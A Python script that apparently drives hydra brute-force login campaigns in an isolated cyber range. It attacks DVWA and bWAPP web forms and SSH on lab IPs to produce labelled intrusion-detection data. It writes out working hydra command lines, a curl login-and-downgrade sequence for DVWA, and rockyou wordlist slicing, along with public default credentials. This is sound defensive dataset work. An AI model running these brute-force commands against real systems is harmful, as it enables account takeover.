#!/usr/bin/env python3
# /// script
# requires-python = ">=3.10"
# dependencies = []
# ///
"""C1 wave-2 BRUTEFORCE driver (campaign c1r-brute). Authorized isolated MIST Cyber Range only.

Runs hydra from the attacker containers (docker exec) against the bruteforce victim shard
(192.0.2.147/.148) and writes, per run, a raw hydra log + a manifest entry. Victim-side capture is
started separately with capture_victim.py (see RUN_NOTES.md). Non-destructive: login attempts only.

Honest outcome derivation (D1/D2): a run is `success` ONLY if hydra's recovered pair is exactly the
seeded PUBLIC training credential; `target_declined` ONLY if hydra COMPLETED ("0 valid password
found", every planned attempt sent, no abort marker); anything else is `fail` (never mislabelled).
No SSH/admin credential is ever placed in a wordlist and no password is printed to stdout.

Matrix deviations (see RUN_NOTES.md): apps sit at the web root on these victims (/login.php, not
/dvwa/ or /bWAPP/); S25's `http-get` has no Basic-auth challenge to attack, so it drives DVWA's real
GET login form (http-get-form on /vulnerabilities/brute/); S03 uses a non-capture username.
"""
from __future__ import annotations

import argparse
import json
import re
import subprocess
import sys
import time
from datetime import datetime, timezone
from pathlib import Path

ROOT = Path(__file__).resolve().parents[3]            # cyber_range_nids/
ART = ROOT / "pipeline_code/artifacts"
CAMPAIGN = "c1r-brute"
LOGDIR = ART / "logs" / CAMPAIGN
MANIFEST = ART / "manifests" / f"manifest_{CAMPAIGN}.jsonl"
SOURCES = {"attacker-src-68": "203.0.113.68", "attacker-src-69": "203.0.113.69"}
SRC_NAMES = list(SOURCES)
VICTIMS = [147, 148]
ABORT_RE = re.compile(r"child died|all children disabled|\[ERROR\]|Too many connection errors", re.I)
HIT_RE = re.compile(r"login:\s+(\S+)\s+password:\s+(\S+)")
SEEDED = {"S24": ("bee", "bug"), "S25": ("admin", "password"), "S04": ("admin", "password")}
SSH_USER = "admin"           # NOT the capture account (labadmin): avoids locking out our own control plane

# scenario -> dict(raw_label, port, threads, wrong_n, seed_frac, seeded)
SCEN = {
    "S24": dict(label="BruteForce-HTTP", port=8082, t=6, n=110, seed=0.45, svc="http-post-form"),
    "S25": dict(label="BruteForce-HTTP", port=8081, t=8, n=110, seed=0.55, svc="http-get-form"),
    "S04": dict(label="BruteForce-Web", port=8081, t=4, n=110, seed=0.50, svc="http-post-form"),
    "S03": dict(label="BruteForce-SSH", port=22, t=4, n=100, seed=None, svc="ssh"),
}
ORDER = ["S24", "S25", "S04", "S03"]


def sh(cmd: list[str], inp: str | None = None, timeout: int = 900) -> subprocess.CompletedProcess:
    return subprocess.run(cmd, input=inp, capture_output=True, text=True, timeout=timeout)


def dexec(c: str, script: str, timeout: int = 900) -> subprocess.CompletedProcess:
    return sh(["docker", "exec", "-i", c, "sh", "-c", script], timeout=timeout)


def rockyou_slice(c: str, start: int, n: int) -> list[str]:
    out = dexec(c, f"sed -n '{start},{start + n * 2}p' /usr/share/wordlists/rockyou.txt").stdout
    seen, res = set(), []
    for w in out.splitlines():
        w = w.strip()
        if w and w.isascii() and w.isprintable() and ":" not in w and w not in seen:
            seen.add(w)
            res.append(w)
    return res


def build_wordlist(c: str, sid: str, rnd: int, vi: int) -> tuple[list[str], int | None]:
    cfg = SCEN[sid]
    banned = {SEEDED[sid][1]} if sid in SEEDED else set()
    start = 1 + (rnd - 1) * 400 + vi * 170 + ORDER.index(sid) * 33     # distinct slice per run
    words = [w for w in rockyou_slice(c, start, cfg["n"] + 20) if w not in banned][: cfg["n"]]
    pos = None
    if sid in SEEDED:
        pos = int(len(words) * (cfg["seed"] + 0.03 * ((rnd + vi) % 3)))
        words.insert(pos, SEEDED[sid][1])
    return words, pos


def dvwa_session(c: str, victim: str) -> str | None:
    """Pre-authenticate to DVWA with the public training credential at security=low and echo the PHPSESSID.
    (Setup traffic precedes the hydra window; the hydra run then brute-forces the GET login form.)"""
    s = f"""
B=http://{victim}:8081; J=$(mktemp); cd /tmp
T=$(curl -s -m8 -c $J $B/login.php | grep -o '[0-9a-f]\\{{32\\}}' | head -1)
curl -s -m8 -b $J -c $J -o /dev/null -d "username=admin&password=password&Login=Login&user_token=$T" $B/login.php
T2=$(curl -s -m8 -b $J $B/security.php | grep -o 'user_token. value=.[0-9a-f]*' | grep -o '[0-9a-f]\\{{32\\}}')
curl -s -m8 -b $J -c $J -o /dev/null -d "security=low&seclev_submit=Submit&user_token=$T2" $B/security.php
awk '/PHPSESSID/{{print $7}}' $J; rm -f $J
"""
    r = dexec(c, s, 60).stdout.strip().splitlines()
    return r[-1] if r and re.fullmatch(r"[0-9a-f]{20,40}", r[-1]) else None


def hydra_cmd(sid: str, victim: str, wl: str) -> str | None:
    cfg = SCEN[sid]
    t, p = cfg["t"], cfg["port"]
    base = f"cd /tmp && rm -f hydra.restore && hydra -I -V -t {t} -P {wl}"
    if sid == "S24":
        return (f"{base} -l bee -f -s {p} {victim} http-post-form "
                f"'/login.php:login=^USER^&password=^PASS^&security_level=0&form=submit:S=Welcome'")
    if sid == "S04":   # matrix-faithful stock hydra vs DVWA /login.php; per-session anti-CSRF user_token (hydra cannot
        # replay it: probed -- even a pre-fetched token is invalidated by hydra's own redirect-follow GET) rejects every attempt
        return (f"{base} -l admin -f -s {p} {victim} http-post-form "
                f"'/login.php:username=^USER^&password=^PASS^&Login=Login:S=Logout'")
    if sid == "S03":
        return f"{base} -l {SSH_USER} -f {victim} ssh"
    return None   # S25 built with a session cookie in run_one


def run_one(sid: str, rnd: int, vi: int, src: str, seqs: dict, campaign_tag: str) -> dict:
    victim = f"192.0.2.{VICTIMS[vi]}"
    cfg = SCEN[sid]
    words, pos = build_wordlist(src, sid, rnd, vi)
    wl = f"/tmp/wl_{sid}_r{rnd}_{VICTIMS[vi]}.txt"
    sh(["docker", "exec", "-i", src, "sh", "-c", f"cat > {wl}"], inp="\n".join(words) + "\n", timeout=30)
    t0 = datetime.now(timezone.utc)      # window opens BEFORE any victim-facing setup traffic
    if sid == "S25":
        sess = dvwa_session(src, victim)
        if not sess:
            raise RuntimeError(f"S25 setup failed on {victim} (no DVWA session)")
        cmd = (f"cd /tmp && rm -f hydra.restore && hydra -I -V -t {cfg['t']} -P {wl} -l admin -f -s {cfg['port']} "
               f"{victim} http-get-form '/vulnerabilities/brute/:username=^USER^&password=^PASS^&Login=Login:"
               f"g=:H=Cookie\\: PHPSESSID={sess}; security=low:S=Welcome to the password protected area'")
    else:
        cmd = hydra_cmd(sid, victim, wl)
    p = dexec(src, cmd + " 2>&1", 1200)
    t1 = datetime.now(timezone.utc)
    out = p.stdout
    hits = HIT_RE.findall(out)
    attempts = len(re.findall(r"^\[ATTEMPT\]", out, re.M))
    aborted = bool(ABORT_RE.search(out))
    completed = ("valid password found" in out) and not aborted
    expected = SEEDED.get(sid)
    if hits == [expected] and not aborted:
        outcome, mode = "success", None
    elif not hits and "0 valid password found" in out and not aborted and attempts == len(words):
        outcome, mode = "target_declined", "target_declined"
    else:
        outcome, mode = "fail", ("command_bug" if aborted or hits else "service_down")
    octet = str(VICTIMS[vi])                 # entry_id octet = VICTIM last octet (as c1r:recon)
    seq_key = (sid, rnd, octet)
    seqs[seq_key] = seqs.get(seq_key, 0) + 1
    eid = f"c1r:{sid}:r{rnd}:{octet}:{seqs[seq_key]:04d}"
    LOGDIR.mkdir(parents=True, exist_ok=True)
    # raw hydra stdout; S03 logs contain only WRONG candidate passwords; no real credential is ever in a wordlist
    (LOGDIR / (eid.replace(":", "_") + ".log")).write_text(out + f"\n# exit_code={p.returncode}\n")
    entry = {
        "entry_id": eid, "campaign_id": CAMPAIGN, "scenario_id": sid, "round": rnd,
        "raw_label": cfg["label"], "attack_taxonomy": "bruteforce", "tool_name": "hydra",
        "attacker_ip": SOURCES[src], "source_container": src, "source_arm": "heterogeneous",
        "victim_ips": [victim], "service": cfg["svc"], "service_port": cfg["port"],
        "start_utc": t0.isoformat(), "end_utc": t1.isoformat(), "exit_code": p.returncode,
        "attempt_outcome": outcome, "failure_mode": mode,
        "outcome_class": {"success": "success", "target_declined": "partial"}.get(outcome, "fail"),
        "per_victim_outcome": {victim: outcome},
        "objective_confirmed": outcome == "success",
        "recovered_credential": f"{expected[0]}:{expected[1]}" if outcome == "success" else None,
        "attempts_planned": len(words), "attempts_sent": attempts, "seed_position": pos,
        "hydra_threads": cfg["t"], "hydra_log": f"logs/{CAMPAIGN}/{eid.replace(':', '_')}.log",
        "label_confidence": "high", "campaign_tag": campaign_tag,
        "framework": {"attack": "T1110.001", "tactic": "TA0006", "owasp": "A07:2021", "cwe": "CWE-307"},
        "notes": ("DVWA anti-CSRF user_token defeats stock hydra form brute force (seeded cred IS in the wordlist, not recoverable): attempts reached the app and were rejected"
                  if sid == "S04" else
                  "S25 drives DVWA GET login form (http-get-form, security=low session)" if sid == "S25" else ""),
    }
    with MANIFEST.open("a") as f:
        f.write(json.dumps(entry) + "\n")
    print(f"  {eid:<24} {sid} r{rnd} {src[-2:]}->{victim:<14} {outcome:<16} attempts={attempts}/{len(words)} "
          f"hits={len(hits)} {(t1 - t0).total_seconds():.0f}s", flush=True)
    return entry


def main(argv: list[str]) -> int:
    ap = argparse.ArgumentParser()
    ap.add_argument("--rounds", default="1,2,3")
    ap.add_argument("--scenarios", default=",".join(ORDER))
    ap.add_argument("--gap", type=int, default=75, help="seconds between rounds (anti-leakage spacing)")
    ap.add_argument("--tag", default="c1r-brute-main")
    a = ap.parse_args(argv)
    MANIFEST.parent.mkdir(parents=True, exist_ok=True)
    rounds = [int(x) for x in a.rounds.split(",")]
    seqs: dict = {}
    for ri, rnd in enumerate(rounds):
        print(f"== round {rnd} {datetime.now(timezone.utc):%H:%M:%S}Z", flush=True)
        for si, sid in enumerate(a.scenarios.split(",")):
            for vi in range(len(VICTIMS)):
                src = SRC_NAMES[(rnd + si + vi) % len(SRC_NAMES)]   # alternate the two containers
                run_one(sid, rnd, vi, src, seqs, a.tag)
                time.sleep(3)
        if ri < len(rounds) - 1:
            time.sleep(a.gap)
    return 0


if __name__ == "__main__":
    sys.exit(main(sys.argv[1:]))
